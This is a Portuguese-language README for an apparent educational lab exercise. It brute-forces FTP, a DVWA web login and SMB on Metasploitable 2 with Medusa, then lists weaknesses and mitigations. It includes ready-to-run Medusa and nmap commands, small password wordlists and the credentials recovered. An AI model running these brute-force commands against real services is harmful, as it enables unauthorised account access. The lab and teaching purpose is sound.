# Ataque de Brute Force de Senhas com Medusa e Kali Linux
Projeto desenvolvido como parte de um desafio prático de segurança ofensiva, com o objetivo de compreender, executar e documentar ataques de força bruta em diferentes serviços (FTP, aplicações Web e SMB), utilizando o Kali Linux e a ferramenta Medusa em um ambiente de laboratório controlado.

⚠️ Aviso: todos os testes foram realizados exclusivamente em ambiente de laboratório isolado (máquinas vulneráveis criadas para fins educacionais), sem impacto em sistemas de terceiros. As técnicas aqui documentadas têm finalidade exclusivamente educacional.

Objetivos de Aprendizagem
Compreender ataques de força bruta em diferentes serviços (FTP, Web, SMB);
Utilizar o Kali Linux e o Medusa para auditoria de segurança em ambiente controlado;
Documentar processos técnicos de forma clara e estruturada;
Reconhecer vulnerabilidades comuns e propor medidas de mitigação;
Utilizar o GitHub como portfólio técnico para compartilhar documentação e evidência.


## Ambiente

- Atacante: Kali Linux
- Alvo: Metasploitable 2 + DVWA
- Ferramentas: Medusa, Nmap, smbclient, enum4linux
- IP do alvo: `192.168.56.101`

## Estrutura do Repositório

```
.
├── README.md
├── wordlists/   (users.txt, pass.txt, smb_users.txt, senhas_spray.txt)
└── images/      (01-enumeracao-nmap.jpeg, 02-ataque-smb.jpeg, 03-ataque-ftp.jpeg, 04-ataque-web-login.png)
```

## Metodologia e Resultados

### 1. Enumeração (Nmap)

```bash
nmap -sV -p 21,22,80,445,139 192.168.56.101
```

![Enumeração](images/01-enumeracao-nmap.jpeg)

```
21/tcp  open  ftp          vsftpd 2.3.4
22/tcp  open  ssh          OpenSSH 4.7p1 Debian 8ubuntu1
80/tcp  open  http         Apache httpd 2.2.8
139,445/tcp open netbios-ssn Samba smbd 3.X - 4.X
```

### 2. Wordlists

```bash
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
echo -e "123456\npassword\nqwerty\nmsfadmin" > pass.txt
```

### 3. Ataque FTP

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M ftp -t 6
```

![Ataque FTP](images/03-ataque-ftp.jpeg)

**Resultado:** `msfadmin:msfadmin` — `ACCOUNT FOUND: [ftp] ... [SUCCESS]`. Login confirmado manualmente (`230 Login successful`).

### 4. Ataque Web (DVWA)

```bash
medusa -h 192.168.56.101 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m FAIL='Login failed' -t 6
```

![Ataque Web](images/04-ataque-web-login.png)

**Resultado:** login bem-sucedido como `admin` ("You have logged in as 'admin'").

### 5. SMB / Password Spraying

```bash
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

![Ataque SMB](images/02-ataque-smb.jpeg)

**Resultado:** `msfadmin:msfadmin` — `[SUCCESS (ADMIN$ - Access Allowed)]`.

## Vulnerabilidades Identificadas

- Senhas fracas/previsíveis (ex: senha igual ao usuário);
- Sem bloqueio de conta após tentativas falhas;
- Sem autenticação multifator (MFA);
- Serviços legados expostos (FTP, SMB) sem controles adicionais.

## Medidas de Mitigação

- Política de senha forte com expiração;
- Rate limiting / fail2ban após N tentativas;
- Habilitar MFA;
- Restringir ou substituir FTP/SMB por alternativas seguras (ex: SFTP).

**Autor:** Yasmin Nascimento — Desafio de segurança ofensiva.
